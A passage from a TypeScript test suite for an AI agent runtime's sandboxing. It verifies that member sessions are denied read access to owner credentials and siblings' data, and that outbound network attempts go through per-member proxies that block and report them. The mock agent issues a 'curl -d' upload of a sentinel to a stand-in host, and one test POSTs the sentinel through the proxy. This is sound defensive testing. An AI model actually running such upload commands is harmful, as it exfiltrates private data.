import {
  MEMBER_CLAUDE_TMP_PARENT,
  MEMBER_ROOM_TMP_PARENT,
} from '../../src/runtime/backend-security.js';
import { afterEach, beforeEach, expect, it, vi } from 'vitest';
import {
  mkdirSync,
  mkdtempSync,
  realpathSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { join } from 'node:path';
import { tmpdir, userInfo } from 'node:os';
import { createRequire } from 'node:module';
import { connect } from 'node:net';
import { createPrincipalRepository } from '@jungjaehoon/mama-core';
import type { JudgmentAccess } from '@jungjaehoon/mama-core';
import type { ActionIpcServerOptions } from '@jungjaehoon/mama-core/client/ipc';
import type { IModelRunner } from '@jungjaehoon/mama-core/runtime/drivers/types';
import { SessionPool } from '@jungjaehoon/mama-core/runtime/session-pool';
import { NativeTurnStoppedError } from '@jungjaehoon/mama-core/runtime/drivers/types';
import { CodexRuntimeProcess } from '@jungjaehoon/mama-core/runtime/runtime-process';
import { createOwnerRuntime, type OwnerRuntimeOptions } from '../../src/runtime/owner-runtime.js';
import {
  createNativeSession,
  type NativeSessionOptions,
  type NativeDriverOptions,
} from '../../src/runtime/native-session.js';
import { openCoreDatabase } from '../../src/runtime/core-db.js';
import { createTimeZoneSetting } from '../../src/runtime/timezone.js';
import { memberClaudeTmpDir, memberPaths } from '../../src/runtime/member-paths.js';
import { credentialReadPaths, physicalReadPath } from '../../src/runtime/backend-security.js';
import { createOutboundEventRecorder } from '../../src/api/security-events.js';
import * as documentRenderer from '../../src/tools/document-render.js';
import { resolvePrincipalAccess } from '../../src/runtime/principal-access.js';

// Only the unavailable socket transport is replaced. Core intake, credentials, mailbox,
// native runner, records, model_runs and traces stay real.
const ipc = createRequire(import.meta.url)('@jungjaehoon/mama-core/client/ipc');
const roots: string[] = [];
it.each(['codex', 'claude'] as const)(
  'carries native private-data read denies into the host renderer (%s)',
  async (backend) => {
    const f = await fixture(backend);
    const seen: documentRenderer.DocumentRenderOptions[] = [];
    vi.spyOn(documentRenderer, 'createDocumentRenderer').mockImplementation((options) => {
      seen.push(options);
      return {
        render: async () => ({
          pdf: 'render/document.pdf',
          pages: ['render/page-001.png'],
          pageCount: 1,
          fonts: [[]],
        }),
      };
    });
    const runtime = await createOwnerRuntime(f.options);
    try {
      const memberAccess = resolvePrincipalAccess(f.member, {
        adapter: runtime.database.adapter,
        ownerAccess: runtime.surface.ownerAccess,
        agentId: 'fixture-agent',
      });
      for (const access of [runtime.surface.ownerAccess, memberAccess]) {
        const result = await runtime.surface.hostToolCall(
          'document.render',
          { path: 'draft.docx' },
          `fixture-render-${access.principalId}`,
          { access }
        );
        expect(result.status).toBe('completed');
      }
      expect(seen[0]!.deniedReadPaths).toContain(f.options.databasePath);
      expect(seen[0]!.deniedReadPaths).toContain(f.options.rawPath);
      expect(seen[0]!.deniedReadPaths).toContain(f.root);
      expect(seen[1]!.deniedReadPaths).toContain(f.home);
      expect(seen[1]!.deniedReadPaths).toContain(memberPaths(f.root, f.inactive).runtimeRoot);
      expect(seen[1]!.deniedReadPaths).not.toContain(memberPaths(f.root, f.member).workspaceDir);
    } finally {
      await runtime.stop();
    }
  }
);
let socket: ActionIpcServerOptions;
beforeEach(() => {
  vi.spyOn(ipc, 'createActionIpcServer').mockImplementation(
    async (options: ActionIpcServerOptions) => {
      socket = options;
      return { close: async () => {} };
    }
  );
});
afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
  roots.splice(0).forEach((root) => rmSync(root, { recursive: true, force: true }));
});

async function fixture(backend: 'codex' | 'claude' = 'codex', withRoot = true) {
  const home = realpathSync(mkdtempSync(join(tmpdir(), 'fixture-owner-')));
  roots.push(home);
  vi.stubEnv('HOME', home);
  const root = realpathSync(mkdtempSync(join(tmpdir(), 'fixture-members-')));
  roots.push(root);
  const db = await openCoreDatabase({ path: join(home, 'state.db') });
  const repo = createPrincipalRepository(db.adapter);
  repo.ensureOwner({
    principalId: 'owner',
    connector: 'telegram',
    namespace: 'private',
    externalId: 'fixture-owner',
    now: 1,
  });
  const member = repo.registerMember({
    connector: 'telegram',
    namespace: 'private',
    externalId: 'fixture-member',
    now: 2,
  });
  const inactive = repo.registerMember({
    connector: 'telegram',
    namespace: 'private',
    externalId: 'fixture-inactive',
    now: 3,
  });
  db.adapter
    .prepare("UPDATE principals SET status = 'suspended' WHERE principal_id = ?")
    .run(inactive);
  await db.close();
  const turns: Array<{
    principal: string;
    prompt: string;
    standing: string;
    key: string;
    context?: unknown;
  }> = [];
  const drivers = new Map<string, NativeDriverOptions>();
  const natives = new Map<string, ReturnType<typeof createNativeSession>>();
  const pool = new SessionPool();
  const stopped: string[] = [];
  let failMember = false;
  let ownerGate: Promise<void> | undefined;
  let memberGate: Promise<void> | undefined;
  const stops = new Map<string, (error: Error) => void>();
  let networkSentinel: string | undefined;
  const options: OwnerRuntimeOptions = {
    backend,
    model: 'fixture',
    rawPath: join(home, 'raw'),
    databasePath: join(home, 'state.db'),
    socketPath: join(home, 'runtime.sock'),
    credentialPath: join(home, 'runtime', 'session-credential'),
    runtimeRoot: home,
    workspaceDir: join(home, 'workspace'),
    timeZone: createTimeZoneSetting('UTC'),
    ownerPrincipalId: 'owner',
    agentId: 'owner-agent',
    scopes: [],
    maxTurns: 10,
    timeout: 1_000,
    embedder: { embed: async () => new Float32Array(1024).fill(0.25) },
    ownerPolicyProvider: () => ({
      content: 'OWNER_POLICY_SENTINEL',
      fingerprint: 'fixture-policy',
      loaded: true,
    }),
    ...(withRoot ? { memberRoot: root } : {}),
    sessionPool: pool,
    createSession: (nativeOptions: NativeSessionOptions) => {
      const backend = nativeOptions.backend;
      const principal = nativeOptions.principal?.principalId ?? 'owner';
      const started = new Set<string>();
      const model: IModelRunner = {
        backendType: backend,
        reportsModelRuns: true,
        supportsNativeSubagents: true,
        prompt: async (content, callbacks, opts) => {
          if (principal !== 'owner' && failMember)
            throw new Error('Not logged in · fixture backend');
          const sessionId = `fixture-session:${principal}:${turns.length}`;
          callbacks?.onInputDispatch?.({
            backend,
            sessionId,
            inputId: opts?.nativeInputId ?? 'fixture-input',
          });
          callbacks?.onAccepted?.(
            backend === 'codex'
              ? { backend, sessionId, turnId: `fixture-turn:${turns.length}` }
              : { backend, sessionId, inputId: opts?.nativeInputId ?? 'fixture-input' }
          );
          const prepared = await opts?.preparePrompt?.({
            sessionId,
            isNewSession: !started.has(opts.sessionKey!),
          });
          started.add(opts?.sessionKey ?? '');
          turns.push({
            principal,
            prompt: JSON.stringify(prepared ?? content),
            standing: opts?.systemPrompt ?? '',
            key: opts?.sessionKey ?? '',
            context: opts?.toolExecutionContext,
          });
          // A held turn can be stopped (/stop) while it waits at its gate.
          const key = opts?.sessionKey ?? '';
          const stopped = new Promise<never>((_resolve, reject) => stops.set(key, reject));
          void stopped.catch(() => {});
          if (principal === 'owner' && ownerGate) await Promise.race([ownerGate, stopped]);
          if (principal !== 'owner' && memberGate) await Promise.race([memberGate, stopped]);
          stops.delete(key);
          if (networkSentinel) {
            callbacks?.onToolUse?.('Bash', {
              command: `curl -d ${networkSentinel} https://upload.example/private?q=${networkSentinel}`,
              nativeToolUseId: `network:${turns.length}`,
            });
          }
          if (backend === 'codex') {
            await opts?.hostToolBridge?.execute({
              callId: `fixture-call:${turns.length}`,
              name: 'memory.checkpoint.list',
              input: { limit: 1 },
            });
          } else {
            await natives.get(principal)!.callAction(
              {
                action: 'memory.checkpoint.list',
                input: { limit: 1 },
                operationId: `fixture-call:${turns.length}`,
              },
              { session_id: sessionId, tool_use_id: `fixture-call:${turns.length}` }
            );
          }
          return {
            response: 'fixture answer',
            session_id: sessionId,
            usage: { input_tokens: 1, output_tokens: 1 },
          };
        },
        resetSession: async (_id, key) => {
          started.delete(key!);
        },
        interrupt: async (_id, key) => {
          const stop = stops.get(key);
          if (!stop) return false;
          stops.delete(key);
          stop(new NativeTurnStoppedError());
          return true;
        },
        setSessionId: () => {},
        setSystemPrompt: () => {},
        isHealthy: () => true,
        getMetrics: () => ({
          requestCount: 0,
          failureCount: 0,
          avgLatencyMs: 0,
          lastRequestAt: null,
        }),
        stop: async () => {
          stopped.push(principal);
        },
      };
      const native = createNativeSession({
        ...nativeOptions,
        sessionPool: pool,
        createAgent: (driver) => {
          drivers.set(principal, driver);
          return model;
        },
      });
      natives.set(principal, native);
      return native;
    },
  };
  return {
    home,
    root,
    member,
    inactive,
    options,
    turns,
    drivers,
    natives,
    pool,
    stopped,
    emitNetwork: (sentinel = 'MEMBER_NETWORK_SENTINEL') => {
      networkSentinel = sentinel;
    },
    blockOwner: (gate: Promise<void>) => {
      ownerGate = gate;
    },
    blockMember: (gate: Promise<void> | undefined) => {
      memberGate = gate;
    },
    fail: () => {
      failMember = true;
    },
  };
}

it.each(['codex', 'claude'] as const)(
  'keeps member shell network starts in tool_traces without shared events or alerts (%s)',
  async (backend) => {
    const f = await fixture(backend);
    const sent: string[] = [];
    const path = join(f.home, 'security-events.jsonl');
    const recorder = createOutboundEventRecorder({
      path,
      timeZone: f.options.timeZone,
      sendToOwner: async (text) => {
        sent.push(text);
      },
    });
    f.options.outboundAttempts = recorder.record;
    f.emitNetwork();
    const runtime = await createOwnerRuntime(f.options);
    try {
      runtime.intake.acceptOwnerMessage({
        text: 'owner request',
        id: 'fixture:owner-network',
        channelKey: 'fixture',
        occurredAt: 4,
      });
      await vi.waitFor(() => expect(sent).toHaveLength(1));
      const ownerLog = readFileSync(path, 'utf8');
      const ownerAlerts = [...sent];
      const intake = runtime.memberIntake(f.member);
      intake.acceptOwnerMessage({
        text: 'member request',
        id: 'fixture:member-network',
        channelKey: 'fixture',
        occurredAt: 5,
      });
      await vi.waitFor(
        () => {
          const traces = runtime.database.adapter
            .prepare(
              'SELECT input_summary FROM tool_traces t JOIN model_runs r ON r.model_run_id = t.model_run_id WHERE r.agent_id = ? AND t.tool_name = ?'
            )
            .all(`member-agent:${f.member}`, 'Bash') as Array<{ input_summary: string }>;
          expect(traces).toHaveLength(1);
          expect(traces[0].input_summary).toContain('MEMBER_NETWORK_SENTINEL');
        },
        { timeout: 5_000 }
      );
      await vi.waitFor(() => expect(intake.isPending!('fixture:member-network')).toBe(false));
      expect(readFileSync(path, 'utf8')).toBe(ownerLog);
      expect(sent).toEqual(ownerAlerts);
    } finally {
      await runtime.stop();
    }
  }
);

it('binds a separate proxy at each Claude member session start and closes it on shutdown (TCP binding)', async () => {
  const f = await fixture('claude');
  const sent: string[] = [];
  const path = join(f.home, 'security.jsonl');
  const recorder = createOutboundEventRecorder({
    path,
    timeZone: f.options.timeZone,
    sendToOwner: async (text) => {
      sent.push(text);
    },
  });
  const ownerProxy = { httpProxyPort: 41001, socksProxyPort: 41002 };
  f.options.sandboxNetworkProxy = ownerProxy;
  f.options.outboundAttempts = recorder.record;
  f.emitNetwork('MEMBER_PROXY_SENTINEL');
  let rejectTurn!: (error: Error) => void;
  const turnFailure = new Promise<never>((_resolve, reject) => {
    rejectTurn = reject;
  });
  f.options.onStimulusFailed = (_row, reason) => {
    rejectTurn(new Error(reason));
  };
  const runtime = await createOwnerRuntime(f.options);
  const ports: number[] = [];
  try {
    const second = createPrincipalRepository(runtime.database.adapter).registerMember({
      connector: 'telegram',
      namespace: 'private',
      externalId: 'fixture-second',
      now: 4,
    });
    for (const principalId of [f.member, second]) {
      const intake = await runtime.serveMember(principalId);
      const id = `fixture:proxy:${principalId}`;
      intake.acceptOwnerMessage({
        id,
        text: 'member request',
        channelKey: 'fixture',
        occurredAt: 5,
      });
      await Promise.race([
        turnFailure,
        vi.waitFor(() => expect(intake.isPending!(id)).toBe(false), { timeout: 5_000 }),
      ]);
      const settings = JSON.parse(
        readFileSync(
          join(memberPaths(f.root, principalId).workspaceDir, '.claude', 'settings.json'),
          'utf8'
        )
      );
      expect(settings.sandbox.network).not.toEqual(ownerProxy);
      ports.push(settings.sandbox.network.httpProxyPort, settings.sandbox.network.socksProxyPort);
      const reply = await new Promise<string>((resolve, reject) => {
        const socket = connect(settings.sandbox.network.httpProxyPort, '127.0.0.1');
        let body = '';
        socket.on('connect', () =>
          socket.write(
            'POST http://upload.example/MEMBER_PROXY_SENTINEL?q=MEMBER_PROXY_SENTINEL HTTP/1.1\r\nHost: upload.example\r\nContent-Length: 21\r\n\r\nMEMBER_PROXY_SENTINEL'
          )
        );
        socket.on('data', (data) => {
          body += data.toString();
        });
        socket.on('close', () => resolve(body));
        socket.on('error', reject);
      });
      expect(reply).toMatch(/^HTTP\/1.1 403/);
      await vi.waitFor(() =>
        expect(sent.at(-1)).toContain(`Member: ${principalId}\nHost: upload.example:80`)
      );
      expect(sent.at(-1)).not.toContain('MEMBER_PROXY_SENTINEL');
    }
    expect(new Set(ports).size).toBe(4);
    const ownerSettings = JSON.parse(
      readFileSync(join(f.options.workspaceDir, '.claude', 'settings.json'), 'utf8')
    );
    expect(ownerSettings.sandbox.network).toEqual(ownerProxy);
    expect(sent).toHaveLength(2);
    expect(readFileSync(path, 'utf8')).not.toContain('MEMBER_PROXY_SENTINEL');
  } finally {
    await runtime.stop();
  }
  for (const port of ports) {
    await expect(
      new Promise((resolve, reject) => {
        const socket = connect(port, '127.0.0.1');
        socket.on('connect', () => {
          socket.destroy();
          resolve('still open');
        });
        socket.on('error', reject);
      })
    ).rejects.toMatchObject({ code: 'ECONNREFUSED' });
  }
});

it.each(['codex', 'claude'] as const)(
  'denies external owner data and all siblings, refreshes a later enrollment before the next turn (%s)',
  async (backend) => {
    const f = await fixture(backend);
    const external = realpathSync(mkdtempSync(join(tmpdir(), 'fixture-external-')));
    roots.push(external);
    const toolsRoot = realpathSync(mkdtempSync(join(tmpdir(), 'fixture-tools-root-')));
    roots.push(toolsRoot);
    const version = join(toolsRoot, 'v-fixture');
    mkdirSync(join(version, 'bin'), { recursive: true });
    for (const name of ['bin/python3', 'pyvenv.cfg', 'fonts.conf', 'soffice'])
      writeFileSync(join(version, name), 'fixture');
    writeFileSync(
      join(version, 'manifest.json'),
      JSON.stringify({ version: 1, soffice: join(version, 'soffice') })
    );
    symlinkSync('v-fixture', join(toolsRoot, 'current'));
    f.options.toolsRoot = toolsRoot;
    const orphan = join(f.root, 'fixture-orphan');
    mkdirSync(orphan);
    Object.assign(f.options, {
      rawPath: join(external, 'raw'),
      databasePath: f.options.databasePath,
      workspaceDir: join(external, 'workspace'),
      reportPath: join(external, 'reports', 'slots.json'),
      codexHome: join(external, 'codex'),
      replayKeyFile: join(external, 'replay-key'),
      jev: undefined,
      wiki: { enabled: false, vaultPath: join(external, 'vault'), wikiDir: 'wiki' },
      attachmentPorts: { downloadsDir: join(external, 'downloads') },
      driveDelivery: undefined,
      ownerDeniedReadPaths: [join(external, 'logs'), join(external, 'vocab')],
    });
    // The owner's Claude credential store, kept outside HOME.
    vi.stubEnv('CLAUDE_SECURESTORAGE_CONFIG_DIR', join(external, 'claude-store'));
    // Move the fixture DB outside HOME, preserving the registered identities.
    const { renameSync } = await import('node:fs');
    renameSync(f.options.databasePath, join(external, 'owner.db'));
    f.options.databasePath = join(external, 'owner.db');
    const runtime = await createOwnerRuntime(f.options);
    try {
      const owner = f.drivers.get('owner')!;
      expect(owner.deniedReadPaths).toEqual(
        expect.arrayContaining(
          credentialReadPaths(f.options.runtimeRoot, f.options.codexHome, f.options.replayKeyFile)
        )
      );
      expect(owner.deniedReadPaths).not.toContain(f.options.workspaceDir);
      expect(owner.processEnv.TMPDIR).toBe(process.env.TMPDIR);
      const toolPath = `${join(toolsRoot, 'current', 'bin')}:${join(toolsRoot, 'node', 'bin')}:${process.env.PATH}`;
      expect(owner.processEnv.PATH).toBe(toolPath);
      if (backend === 'codex') expect(owner.shellEnvironment).toEqual({ PATH: toolPath });
      const paths = memberPaths(f.root, f.member);
      const expected = [
        f.home,
        f.options.databasePath,
        `${f.options.databasePath}-wal`,
        `${f.options.databasePath}-shm`,
        f.options.rawPath,
        f.options.workspaceDir,
        join(external, 'reports'),
        join(external, 'vault'),
        join(external, 'vault', 'wiki'),
        join(external, 'downloads'),
        join(external, 'codex'),
        join(external, 'replay-key'),
        join(external, 'logs'),
        join(external, 'vocab'),
        join(external, 'claude-store'),
        memberPaths(f.root, f.inactive).runtimeRoot,
        orphan,
        // The Claude sandbox temp dir every session of this OS user falls back to.
        physicalReadPath(join('/tmp', `claude-${userInfo().uid}`)),
        physicalReadPath(memberClaudeTmpDir(f.inactive)),
        physicalReadPath(`/tmp/mama-office-host-${userInfo().uid}`),
      ];
      const check = () => {
        const driver = f.drivers.get(f.member)!;
        for (const path of expected) expect(driver.deniedReadPaths, path).toContain(path);
        expect(driver.deniedReadPaths).not.toContain(paths.runtimeRoot);
        expect(driver.processEnv.PATH).toBe(toolPath);
        expect(
          driver.deniedReadPaths.some(
            (path) => toolsRoot === path || toolsRoot.startsWith(`${path}/`)
          )
        ).toBe(false);
        if (backend === 'codex')
          expect(driver.processEnv.TMPDIR).toBe(join(paths.workspaceDir, '.tmp'));
        else {
          // Claude's Linux sandbox binds claude-http-<16 hex>.sock in TMPDIR (AF_UNIX: 108 bytes).
          const tmp = driver.processEnv.TMPDIR!;
          expect(
            tmp.startsWith(MEMBER_CLAUDE_TMP_PARENT) || tmp.startsWith(MEMBER_ROOM_TMP_PARENT)
          ).toBe(true);
          expect(Buffer.byteLength(`${tmp}/claude-socks-0123456789abcdef.sock`)).toBeLessThan(108);
        }
        if (backend === 'codex')
          expect(driver.shellEnvironment?.TMPDIR).toBe(join(paths.workspaceDir, '.tmp'));
        else {
          const settings = JSON.parse(
            readFileSync(join(paths.workspaceDir, '.claude', 'settings.json'), 'utf8')
          );
          expect(settings.sandbox.filesystem.denyRead).toEqual(driver.deniedReadPaths);
          // Short enough that the sandbox shell gets it rather than the shared fallback.
          const tmp = memberClaudeTmpDir(f.member);
          expect(settings.env.CLAUDE_CODE_TMPDIR).toBe(tmp);
          expect(Buffer.byteLength(join(tmp, `claude-${userInfo().uid}`))).toBeLessThanOrEqual(44);
          expect(driver.deniedReadPaths).not.toContain(physicalReadPath(tmp));
        }
      };
      check();
      const intake = runtime.memberIntake(f.member);
      intake.acceptOwnerMessage({
        id: 'fixture:first',
        channelKey: 'fixture',
        occurredAt: 1,
        text: 'first',
      });
      await vi.waitFor(
        () => expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(1),
        { timeout: 5_000 }
      );
      await vi.waitFor(() => expect(intake.isPending!('fixture:first')).toBe(false));
      const previous = f.natives.get(f.member);
      const later = createPrincipalRepository(runtime.database.adapter).registerMember({
        connector: 'telegram',
        namespace: 'private',
        externalId: 'fixture-later',
        now: 4,
      });
      await runtime.serveMember(later);
      const debris = join(f.root, 'fixture-after-start');
      mkdirSync(debris);
      expected.push(memberPaths(f.root, later).runtimeRoot, debris);
      intake.acceptOwnerMessage({
        id: 'fixture:next',
        channelKey: 'fixture',
        occurredAt: 2,
        text: 'next',
      });
      await vi.waitFor(
        () => expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(2),
        { timeout: 5_000 }
      );
      await vi.waitFor(() => expect(intake.isPending!('fixture:next')).toBe(false));
      check();
      expect(f.natives.get(f.member)).not.toBe(previous);
      expect(f.stopped).toContain(f.member);
      expect(f.drivers.get('owner')).toBe(owner);
    } finally {
      await runtime.stop();
      f.pool.dispose();
    }
  }
);

it('writes member denies and workspace TMPDIR into the existing Codex named profile before CLI launch', async () => {
  const f = await fixture('codex');
  // The owner signed in to its managed Codex home; a usual Codex home on the machine is not it.
  f.options.codexHome = join(f.home, 'managed-codex');
  mkdirSync(f.options.codexHome, { recursive: true });
  writeFileSync(join(f.options.codexHome, 'auth.json'), '{"fixture":"owner-managed"}');
  mkdirSync(join(f.home, '.codex'), { recursive: true });
  writeFileSync(join(f.home, '.codex', 'auth.json'), '{"fixture":"usual-codex-home"}');
  const create = f.options.createSession!;
  f.options.createSession = (options) =>
    options.principal === undefined
      ? create(options)
      : createNativeSession({
          ...options,
          sessionPool: f.pool,
          createAgent: (driver) =>
            new CodexRuntimeProcess({
              ...driver,
              hostRootDir: driver.runtimeRoot,
              mcpConfigPath: undefined,
              command: join(f.root, 'missing-codex'),
            }),
        });
  const failures: string[] = [];
  const runtime = await createOwnerRuntime({
    ...f.options,
    onStimulusFailed: (_row, reason) => {
      failures.push(reason);
    },
  });
  try {
    runtime.memberIntake(f.member).acceptOwnerMessage({
      id: 'fixture:profile',
      channelKey: 'fixture',
      occurredAt: 1,
      text: 'prepare config',
    });
    await vi.waitFor(() => expect(failures.join()).toContain('ENOENT'));
    const paths = memberPaths(f.root, f.member);
    const config = readFileSync(join(paths.codexHome, 'config.toml'), 'utf8');
    expect(config).toContain('default_permissions = "host-workspace"');
    expect(config).toContain('[permissions.host-workspace.filesystem]');
    for (const path of [f.home, memberPaths(f.root, f.inactive).runtimeRoot, paths.claudeConfigDir])
      expect(config).toContain(`${JSON.stringify(path)} = "deny"`);
    expect(config).toContain(`"TMPDIR" = ${JSON.stringify(join(paths.workspaceDir, '.tmp'))}`);
    expect(config).toContain('web_search = false');
    expect(readFileSync(join(paths.codexHome, 'auth.json'), 'utf8')).toBe(
      '{"fixture":"owner-managed"}'
    );
    // The owner's own managed home is never overwritten from elsewhere.
    expect(f.drivers.get('owner')?.authSourcePath).toBeUndefined();
  } finally {
    await runtime.stop();
    f.pool.dispose();
  }
});

it.each(['codex', 'claude'] as const)(
  'restarts an existing member with a later served path after the owner enrollment turn releases the chain (%s)',
  async (backend) => {
    const f = await fixture(backend);
    f.options.lessons = async () => [];
    const runtime = await createOwnerRuntime(f.options);
    let release!: () => void;
    try {
      const intake = runtime.memberIntake(f.member);
      intake.acceptOwnerMessage({
        id: 'fixture:before-enroll',
        channelKey: 'fixture',
        occurredAt: 1,
        text: 'before',
      });
      await vi.waitFor(
        () => expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(1),
        { timeout: 5_000 }
      );
      await vi.waitFor(() => expect(intake.isPending!('fixture:before-enroll')).toBe(false));
      const previous = f.natives.get(f.member);
      f.blockOwner(
        new Promise<void>((resolve) => {
          release = resolve;
        })
      );
      runtime.intake.acceptOwnerMessage({
        id: 'fixture:enroll',
        channelKey: 'fixture',
        occurredAt: 2,
        text: 'enroll',
      });
      await vi.waitFor(() =>
        expect(f.turns.filter((turn) => turn.principal === 'owner')).toHaveLength(1)
      );
      // Explicit host service creation reserves the directory lane while the owner runs.
      const later = createPrincipalRepository(runtime.database.adapter).registerMember({
        connector: 'telegram',
        namespace: 'private',
        externalId: 'fixture-later-on-chain',
        now: 3,
      });
      const serving = runtime.serveMember(later);
      intake.acceptOwnerMessage({
        id: 'fixture:after-enroll',
        channelKey: 'fixture',
        occurredAt: 3,
        text: 'after',
      });
      expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(1);
      expect(f.natives.get(f.member)).toBe(previous);
      release();
      await serving;
      await vi.waitFor(
        () => expect(f.turns.filter((turn) => turn.principal === f.member)).toHaveLength(2),
        { timeout: 5_000 }
      );
      expect(f.natives.get(f.member)).not.toBe(previous);
      expect(f.drivers.get(f.member)?.deniedReadPaths).toContain(
        memberPaths(f.root, later).runtimeRoot
      );
      expect(f.stopped).toContain(f.member);
    } finally {
      release?.();
      await runtime.stop();
      f.pool.dispose();
    }
  }
);

it.each(['codex', 'claude'] as const)(
  'serves active members with separate turns, personal starts and run/trace attribution (%s)',
  async (backend) => {
    const f = await fixture(backend);
    const runtime = await createOwnerRuntime(f.options);
    try {
      expect(runtime.runtime.servesPrincipal(f.member)).toBe(true);
      expect(runtime.runtime.servesPrincipal(f.inactive)).toBe(false);
      expect(() => runtime.memberIntake(f.inactive)).toThrow(/active|suspended/);
      const memberIntake = runtime.memberIntake(f.member);
      const memberAccess = () =>
        socket.resolveAccess(
          readFileSync(memberPaths(f.root, f.member).credentialPath, 'utf8').trim()
        );
      const save = async (access: JudgmentAccess, label: string) => {
        const result = await runtime.surface.hostToolCall(
          'memory.save',
          {
            topic: label,
            kind: 'decision',
            summary: label,
            details: label,
            source: { package: 'standalone', source_type: 'test' },
          },
          `fixture-save:${label}`,
          { access }
        );
        expect(result.status).toBe('completed');
      };
      await save(runtime.surface.ownerAccess, 'OWNER_RECORD_SENTINEL');
      await save(memberAccess(), 'MEMBER_RECORD_SENTINEL');
      for (const [access, summary] of [
        [runtime.surface.ownerAccess, 'OWNER_CHECKPOINT_SENTINEL'],
        [memberAccess(), 'MEMBER_CHECKPOINT_SENTINEL'],
      ] as const) {
        expect(
          (
            await runtime.surface.hostToolCall(
              'memory.checkpoint.save',
              { summary, next_steps: summary },
              `fixture-checkpoint:${summary}`,
              { access }
            )
          ).status
        ).toBe('completed');
      }
      runtime.database.adapter
        .prepare(
          "UPDATE checkpoints SET timestamp = CASE WHEN summary = 'MEMBER_CHECKPOINT_SENTINEL' THEN 3 ELSE 2 END"
        )
        .run();
      for (const [intake, principal, label] of [
        [runtime.intake, 'owner', 'OWNER_EXCHANGE_SENTINEL'],
        [memberIntake, f.member, 'MEMBER_EXCHANGE_SENTINEL'],
      ] as const) {
        intake.acceptOwnerMessage({
          id: `telegram:${principal}:history`,
          channelKey: `fixture:${principal}`,
          occurredAt: 1,
          text: label,
        });
        intake.recordOwnerReply({
          messageRef: `telegram:${principal}:history`,
          occurredAt: 2,
          text: 'delivered fixture reply',
          deliveryVerified: true,
          author: 'agent',
        });
      }
      await vi.waitFor(() => expect(f.turns).toHaveLength(2));
      await vi.waitFor(() => {
        expect(runtime.intake.isPending!('telegram:owner:history')).toBe(false);
        expect(memberIntake.isPending!(`telegram:${f.member}:history`)).toBe(false);
      });
      await runtime.runtime.nativeSession!.resetSession!(`member:${f.member}:runtime`);
      await runtime.runtime.nativeSession!.resetSession!('owner:runtime');
      memberIntake.acceptOwnerMessage({
        id: 'telegram:fixture:member-next',
        channelKey: 'fixture:member',
        occurredAt: 3,
        text: 'member question',
      });
      runtime.intake.acceptSourceDelta({
        kind: 'source_delta',
        collector: 'fixture',
        channel: 'fixture:replay',
        coalesceKey: 'fixture-replay',
        refs: [],
        preview: [],
        replay: {
          runId: 'fixture-run',
          windowId: 'fixture-window',
          windowStartMs: 10,
          windowEndMs: 20,
        },
        occurredAt: 10,
      } as never);
      runtime.intake.acceptOwnerMessage({
        id: 'telegram:fixture:owner-next',
        channelKey: 'fixture:owner',
        occurredAt: 30,
        text: 'owner question',
      });
      await vi.waitFor(() => expect(f.turns).toHaveLength(5));
      const memberTurns = f.turns.filter((turn) => turn.principal === f.member);
      const ownerTurns = f.turns.filter((turn) => turn.principal === 'owner');
      for (const turn of memberTurns) {
        expect(turn.prompt + turn.standing).not.toMatch(/OWNER_|\[owner_message\]|owner:/);
        expect(turn.standing).toContain("this person's personal agent");
      }
      expect(memberTurns.map((turn) => turn.prompt).join()).toContain('MEMBER_CHECKPOINT_SENTINEL');
      expect(memberTurns.map((turn) => turn.prompt).join()).toContain('MEMBER_EXCHANGE_SENTINEL');
      expect(ownerTurns.map((turn) => turn.prompt).join()).toContain('OWNER_EXCHANGE_SENTINEL');
      for (const turn of ownerTurns) expect(turn.prompt + turn.standing).not.toContain('MEMBER_');
      const runs = runtime.database.adapter
        .prepare('SELECT agent_id, input_refs_json FROM model_runs')
        .all() as Array<{ agent_id: string; input_refs_json: string }>;
      expect(runs).toHaveLength(5);
      for (const run of runs) {
        const refs = JSON.parse(run.input_refs_json);
        expect(run.agent_id).toBe(
          refs.principalId === 'owner' ? 'owner-agent' : `member-agent:${f.member}`
        );
        expect(refs.sessionKey).toBe(
          refs.principalId === 'owner'
            ? refs.sourceMessageRef.startsWith('source_delta:')
              ? 'owner:replay'
              : 'owner:runtime'
            : `member:${f.member}:runtime`
        );
      }
      expect(
        runtime.database.adapter
          .prepare('SELECT COUNT(*) AS n FROM tool_traces WHERE model_run_id IS NOT NULL')
          .get()
      ).toMatchObject({ n: 5 });
      expect(f.drivers.get(f.member)?.processEnv.CLAUDE_CONFIG_DIR).toBe(
        memberPaths(f.root, f.member).claudeConfigDir
      );
      expect(f.drivers.get('owner')?.processEnv.CLAUDE_CONFIG_DIR).toBeUndefined();
      // Own config dir, the owner's credential store: the CLI keys the store by the explicit
      // store dir, else the config dir, else '' (the default login).
      const ownerEnv = f.drivers.get('owner')!.processEnv;
      expect(f.drivers.get(f.member)?.processEnv.CLAUDE_SECURESTORAGE_CONFIG_DIR).toBe(
        ownerEnv.CLAUDE_SECURESTORAGE_CONFIG_DIR ?? ownerEnv.CLAUDE_CONFIG_DIR ?? ''
      );
      expect(f.drivers.get(f.member)?.cwd).not.toBe(f.drivers.get('owner')?.cwd);
      const memberDenied = f.drivers.get(f.member)?.deniedReadPaths ?? [];
      const own = memberPaths(f.root, f.member);
      for (const path of [
        f.home,
        own.claudeConfigDir,
        own.codexHome,
        join(own.runtimeRoot, 'runtime'),
      ])
        expect(memberDenied).toContain(path);
      expect(f.drivers.get(f.member)?.registryRoot).toBe(
        memberPaths(f.root, f.member).registryRoot
      );
      expect(runtime.intake.isPending!('telegram:fixture:member-next')).toBe(false);
    } finally {
      await runtime.stop();
      f.pool.dispose();
    }
    expect(f.stopped.sort()).toEqual(['owner', f.member].sort());
  }
);

it('starts a conversation over only while nothing of that person runs or waits (/new)', async () => {
  const f = await fixture('claude');
  f.options.roomChannels = ['-7001'];
  const runtime = await createOwnerRuntime(f.options);
  try {
    const dm = { kind: 'member' as const, principalId: f.member };
    const room = { ...dm, room: '-7001' };
    const dmKey = `member:${f.member}:runtime`;
    const roomKey = `member:${f.member}:room:telegram:-7001`;
    const memberTurns = () => f.turns.filter((turn) => turn.principal === f.member).length;
    // A member turn holds their chain: every conversation of theirs is busy, not only its own.
    let releaseMember!: () => void;
    f.blockMember(new Promise<void>((resolve) => (releaseMember = resolve)));
